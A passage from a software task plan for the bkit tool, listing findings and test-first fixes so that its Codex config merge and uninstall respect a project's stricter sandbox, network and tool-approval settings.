      **Severity:** MEDIUM · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/engine/checks/after/host-permissions.ts:301` · **Round:** 1
  - **Approval:** the owner approved this change to `.bkit/core/engine/checks/after/host-permissions.ts` as built in `30b516921`, on 2026-12-30 ("Q65 A", [Q65](https://github.com/cbartens/bkit/issues/1282#issuecomment-8214619905); recorded in `build-decision-1-4.md` Q2)
  - **DONE WHEN:** `bkit check` raises one read-only advisory that names the project `.codex/config.toml` when it sets both `sandbox_mode`, in either quote style, and `default_permissions`, and says to remove `sandbox_mode` with any `[sandbox_workspace_write]` table; the merge still leaves the consumer's key as written
  - **TEST FIRST:**
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `flags a legacy sandbox_mode in the project Codex config` fails on no finding being raised for a project file that holds both `sandbox_mode` and `default_permissions = "bkit"`

<!-- bkit:task 9 end -->
<!-- bkit:task 10 start -->

- [x] **TASK 10:** A consumer makes every `codex_app` tool prompt with a server-wide `default_tools_approval_mode = "prompt"`, and `bkit upgrade` approves four of those tools without a word
      **Severity:** MEDIUM · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/engine/install/codex-config.ts:55` · **Round:** 1
  - **DONE WHEN:** when the consumer's `codex_app` table sets `default_tools_approval_mode` to any value other than `"approve"`, the merge adds no per-tool approval, and `bkit check` reports no drift for it, because it finds drift with the merge itself
  - **TEST FIRST:**
    - `.bkit/core/engine/install/codex-config.test.ts` `adds no codex_app tool approval under a stricter server-wide approval mode` fails on the merged text holding `create_thread.approval_mode = "approve"`

<!-- bkit:task 10 end -->
<!-- bkit:task 11 start -->

- [x] **TASK 11:** `bkit uninstall --codex` removes `[permissions.bkit]` but keeps a line that still selects it, so the project config names a profile that no longer exists
      **Severity:** MEDIUM · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/engine/install/codex-config.ts:131` · **Round:** 1
  - **DONE WHEN:** after a strip, no remaining `default_permissions` or `extends` value names `bkit` unless `[permissions.bkit]` is still defined: a single-quoted `'bkit'` selector is removed as bkit's own, because the quote style does not change the value, and the `bkit` profile tables stay while any remaining line names them. Otherwise the strip removes every entry that holds bkit's value (TASK 13)
  - **TEST FIRST:**
    - `.bkit/core/engine/install/codex-config.test.ts` `strips a single-quoted bkit selector together with the profile it names` fails on the strip returning `default_permissions = 'bkit'` instead of `null`
    - `.bkit/core/engine/install/codex-config.test.ts` `keeps the bkit profile while a consumer profile extends it` fails on the stripped text holding `extends = "bkit"` and no `[permissions.bkit]` table

<!-- bkit:task 11 end -->
<!-- bkit:task 12 start -->

- [x] **TASK 12:** `bkit upgrade` opens the network and writable `.git` and home folders in a profile the consumer had set to read-only, because the merge compares strictness only on the exact same key — gaps carried by TASK 13
      **Severity:** MEDIUM · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/engine/install/codex-config.ts:209` · **Round:** 1
  - **DONE WHEN:** one rule, skip and never weigh up, decides for every entry: the merge does not add an entry that a stricter consumer setting covers. A `[permissions.bkit]` that extends `":read-only"` or a profile name of the consumer's own covers every other entry of that profile; the nearest consumer filesystem key above a path covers it when that key, in either TOML form, holds any value but `"write"`. TASK 10's server-wide mode uses the same rule. A second merge changes nothing, `bkit check` reports no drift for these files, and `dist/` is rebuilt
  - **Changed by the owner on 2026-12-30 ("Q66 B", [Q66](https://github.com/cbartens/bkit/issues/1282#issuecomment-8214710872)):** uninstall removes every entry that holds bkit's value, with no exception for covered entries, a consumer's own identical line included. `codex-config.ts` ends with fewer than its 366 lines at `574cbeba8`. A further gap found in this file is reported, not fixed
  - **TEST FIRST:**
    - `.bkit/core/engine/install/codex-config.test.ts` `adds no network or write grant to a bkit profile that extends read-only` fails on `network.enabled = true` and the three `"write"` entries being added beside `extends = ":read-only"`
    - `.bkit/core/engine/install/codex-config.test.ts` `adds no write grant below a folder the consumer denied or made read-only` fails on `"~/.cache/bkit" = "write"` being added beside `"~/.cache" = "deny"`

<!-- bkit:task 12 end -->
<!-- bkit:group 4 end -->

<!-- bkit:group 5 start -->

### TASK GROUP 5: Make the Codex config merge and strip simpler

<!-- bkit:task 13 start -->

- [x] **TASK 13:** Close the last two gaps in the Codex config merge and strip by taking special cases out
  - **Approval:** the owner chose this round on 2026-12-30 ("Q66 B", [Q66](https://github.com/cbartens/bkit/issues/1282#issuecomment-8214710872); recorded in `build-decision-1-4.md` Q1)
  - **UPDATE:** `.bkit/core/engine/install/codex-config.ts`: in `isCovered`, any value but `"write"` on the nearest folder key counts as closed, so an inline table counts too; drop the list of read-only values there when nothing else needs it
  - **UPDATE:** `.bkit/core/engine/install/codex-config.ts`: `stripCodexConfigToml` removes every entry that holds bkit's value, with no exception for covered entries; the `bkit` profile still stays while a remaining line names it
  - **DONE WHEN:** the merge adds no key below a folder whose nearest key holds anything but `"write"`, in either TOML form; the strip leaves no entry that holds bkit's value, unless a remaining line names the `bkit` profile; comments match the code; `codex-config.ts` has fewer than 366 lines; and `dist/` is rebuilt. A further gap in the merge or the strip is reported with a reproduction, not fixed
  - **TEST FIRST:**
    - `.bkit/core/engine/install/codex-config.test.ts` `strips every entry that holds bkit's value after the consumer tightened a setting` fails on the four tool approvals, the write grants and the network entry staying after a server-wide `"prompt"`, `"~/.cache" = "deny"` or `extends = ":read-only"` is added to a merged file
    - `.bkit/core/engine/install/codex-config.test.ts` `adds no write grant below a folder closed in an inline table or by an unknown value` fails on `"~/.cache/bkit" = "write"` being added beside `"~/.cache" = { "." = "deny" }`
    - `.bkit/core/engine/install/codex-config.test.ts` `adds no codex_app tool approval under a stricter server-wide approval mode` fails on the strip keeping the consumer's own `create_thread.approval_mode = "approve"`, which equals bkit's entry; every merge assertion stays
    - `.bkit/core/engine/install/codex-config.test.ts` `adds no network or write grant to a bkit profile that extends read-only` fails on the strip keeping the consumer's own `network.enabled = true` and `"~/.cache/bkit" = "write"`, which equal bkit's entries; every merge assertion stays
    - `.bkit/core/engine/install/codex-config.test.ts` `adds no write grant below a folder the consumer denied or made read-only` fails on the strip keeping the consumer's own `"~/.cache/bkit" = "write"` below `"~/.cache" = "deny"`; every merge assertion stays

<!-- bkit:task 13 end -->
<!-- bkit:group 5 end -->

<!-- bkit:group 6 start -->

### TASK GROUP 6: Challenge round 2 findings

<!-- bkit:task 14 start -->

- [x] **TASK 14:** A project that has its own Codex agents in `.codex/agents/` but no bkit Codex module gets its `.codex/config.toml` loosened by `bkit upgrade`, and a bare `bkit uninstall` still deletes or edits that file
      **Severity:** MEDIUM · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/engine/install/hosts.ts:27` · **Round:** 2
  - **DONE WHEN:** a `.codex/agents` folder that holds files, none of them named `bkit-*.toml`, does not count as an installed Codex module: `bkit upgrade` and `bkit check` leave `.codex/config.toml` byte-identical, and a bare uninstall decides `preserve`. A folder with a `bkit-*.toml` file still counts, and so does an empty one, as the TASK 8 test of the plan expects. Test fixtures that use `.codex/agents/x.toml` for an installed Codex use a `bkit-` name
  - **TEST FIRST:**
    - `.bkit/core/engine/commands/install/uninstall.test.ts` `a bare uninstall preserves a Codex config beside the project's own Codex agents` fails on `buildDecisionTable` returning `delete` for a file holding only `approval_policy = "on-request"` beside `.codex/agents/reviewer.toml`
    - `.bkit/core/engine/commands/install/upgrade.integration.test.ts` `upgrade leaves a Codex config alone when .codex/agents holds only the project's own agents` fails on the config holding `default_permissions = "bkit"` after `install --claude` and `upgrade`

<!-- bkit:task 14 end -->
<!-- bkit:task 15 start -->

- [x] **TASK 15:** `bkit check` and `providers.md` say that `sandbox_mode` overrides `default_permissions`, but Codex 0.179.0 does the opposite inside one file, so the advice can cost a consumer a stricter setting
      **Severity:** MEDIUM · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/engine/checks/after/host-permissions.ts:259` · **Round:** 2
  - **APPROVED by the owner on 2026-12-30 ("Q69 A", https://github.com/cbartens/bkit/issues/1282#issuecomment-8216617295):** the change of `.bkit/core/engine/checks/after/host-permissions.ts` in the first two points of DONE WHEN, and no more.
  - **DONE WHEN:** (1) A project or home Codex file that holds both `sandbox_mode` and `default_permissions` gets one advisory. It says that Codex uses `default_permissions` and ignores `sandbox_mode`, how to keep either one, and that the `bkit` profile lets commands use the network and write to `.git`, `~/.cache/bkit` and `~/.local/share/direnv/allow`. (2) A project file that holds `sandbox_mode` or `[sandbox_workspace_write]` and no `default_permissions` gets one new advisory: bkit left these settings alone and added no profile, feature worktrees need write access to `.git`, and removing them and running `bkit upgrade` adds the `bkit` profile, with the same list of what it allows. (3) `.bkit/core/.bkit/providers.md` says the same: no sentence there claims that `sandbox_mode` overrides `default_permissions`. `dist/` and the mirrors are rebuilt
  - **TEST FIRST:**
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `says that Codex ignores sandbox_mode beside default_permissions and how to keep either` fails on the text "silently overrides default_permissions" for a project file and for a home file
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `says that bkit left a project's older Codex sandbox settings alone` fails on no finding for a project file with only `sandbox_mode = "read-only"`, and for one with only `[sandbox_workspace_write]`
    - `.bkit/core/engine/checks/after/host-permissions.test.ts` `flags a legacy sandbox_mode in the project Codex config` fails on no finding for a project file with only `sandbox_mode = "workspace-write"`, which Task 9 expected to stay quiet; every other assertion stays

<!-- bkit:task 15 end -->
<!-- bkit:task 16 start -->

- [x] **TASK 16:** A project keeps Codex read-only or offline with its older settings, and `bkit upgrade` switches them off by selecting the `bkit` profile, with no warning
      **Severity:** MEDIUM · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/engine/install/codex-config.ts:48` · **Round:** 2
  - **Decided by the owner on 2026-12-30 ("Q69 A", https://github.com/cbartens/bkit/issues/1282#issuecomment-8216617295):** one more round on `codex-config.ts`, for this rule only. It replaces the limit of "Q66 B" for this task.
  - **DONE WHEN:** when the file uses `sandbox_mode` or `sandbox_workspace_write` at its root, in any TOML form, and sets no `default_permissions`, the merge adds neither `default_permissions` nor any entry under `[permissions.bkit]`. It still adds `approval_policy` and the four `codex_app` approvals. A file that sets `default_permissions`, or uses none of the older settings, merges as before. `sandbox_mode` inside another table, a comment or a string does not count
  - **TEST FIRST:**
    - `.bkit/core/engine/install/codex-config.test.ts` `adds no bkit profile while a project uses Codex's older sandbox settings` fails on `default_permissions = "bkit"` in the merged text of a file with `sandbox_mode = "read-only"`, of one with `sandbox_mode = "danger-full-access"` and of one with only `[sandbox_workspace_write]` and `network_access = false`

<!-- bkit:task 16 end -->
<!-- bkit:group 6 end -->

<!-- bkit:group 7 start -->

### TASK GROUP 7: Planned tests the build took over

<!-- bkit:task 17 start -->

- [x] **TASK 17:** Take over `codex-mcp-approval fires for a missing tracker table and stays quiet once it is approved` from TASK 3
  - **DEPENDS ON:** 16
  - **DONE WHEN:** `.bkit/core/engine/checks/tips/catalogue.test.ts` `codex-mcp-approval fires for a missing tracker table and stays quiet once it is approved` passes
  - **TEST FIRST:**
    - `.bkit/core/engine/checks/tips/catalogue.test.ts` `codex-mcp-approval fires for a missing tracker table and stays quiet once it is approved` fails until TASK 16's code exists: build-plan-tasks in group 6 changed the recorded planned test from TASK 3 at blob 76233725442a9f8a4cbfe2935ac00500c81fbc4a

<!-- bkit:task 17 end -->

<!-- bkit:group 7 end -->

<!-- bkit:group 8 start -->

### TASK GROUP 8: Uninstall leaves a file that Codex loads

<!-- bkit:task 18 start -->

- [ ] **TASK 18:** After `bkit uninstall --codex`, a project's own line can stay below `[permissions.bkit]` with nothing selecting a profile, and Codex 0.179.0 refuses to start in that project
      **Severity:** MEDIUM · **Class:** mechanical · **Fixable:** true · **Location:** `.bkit/core/engine/install/codex-config.ts:291` · **Round:** 3
  - **Decided by the owner on 2026-12-30 ("Q71 B", https://github.com/cbartens/bkit/issues/1282#issuecomment-8219897365):** uninstall removes the whole `bkit` profile, the project's own lines in it included, unless something in the file still selects or extends that profile. One more round on `codex-config.ts`, for this rule only. It replaces the limit of "Q66 B" for this task.
  - **UPDATE:** `.bkit/core/engine/install/codex-config.ts`: `stripCodexConfigToml` counts every assignment and header of the `bkit` profile as bkit's when no remaining line names the profile
  - **UPDATE:** `.bkit/core/.bkit/providers.md`: one sentence in § Codex says that uninstall removes the whole `bkit` profile, own lines included, unless the file still selects or extends it
  - **DEPENDS ON:** 17
  - **DONE WHEN:** after the strip, no line under `[permissions.bkit]` or its sub-tables is left, an empty header included, when no remaining line selects or extends `bkit`. When one does, the profile stays whole. Every line of the project outside the profile stays. A file with neither a `bkit` profile nor an entry that holds bkit's value stays byte-identical. The failure row `codex-config-uninstall-leaves-permissions-without-selector` is closed, `dist/` and the mirrors are rebuilt. In the six existing tests below, only the expectation of what the strip leaves inside the `bkit` profile changes, and every merge assertion stays
  - **TEST FIRST:**
    - `.bkit/core/engine/install/codex-config.test.ts` `removes the whole bkit profile unless a remaining line names it` fails on `[permissions.bkit.filesystem]` left in the stripped text after the project added `"~/.npm" = "write"`, set `.git` to `"read"`, or set `network.enabled = false`. Control: with `default_permissions = "mine"` and a `[permissions.mine]` that extends `bkit`, the profile stays whole
    - `.bkit/core/engine/install/codex-config.test.ts` `writes the bkit cache and direnv filesystem grants and keeps consumer filesystem keys per key` fails on the project's keys left in the profile after the strip
    - `.bkit/core/engine/install/codex-config.test.ts` `keeps a profile name the consumer chose in default_permissions and extends through merge and strip` fails on the project's `extends` left in the `bkit` profile after the strip
    - `.bkit/core/engine/install/codex-config.test.ts` `adds no network or write grant to a bkit profile that extends read-only` fails on `extends` left in the `bkit` profile after the strip
    - `.bkit/core/engine/install/codex-config.test.ts` `adds no write grant below a folder the consumer denied or made read-only` fails on the project's folder key left in the profile after the strip
    - `.bkit/core/engine/install/codex-config.test.ts` `strips every entry that holds bkit's value after the consumer tightened a setting` fails on the tightened key left in the profile after the strip
    - `.bkit/core/engine/install/codex-config.test.ts` `adds no write grant below a folder closed in an inline table or by an unknown value` fails on the project's folder key left in the profile after the strip

<!-- bkit:task 18 end -->

<!-- bkit:group 8 end -->
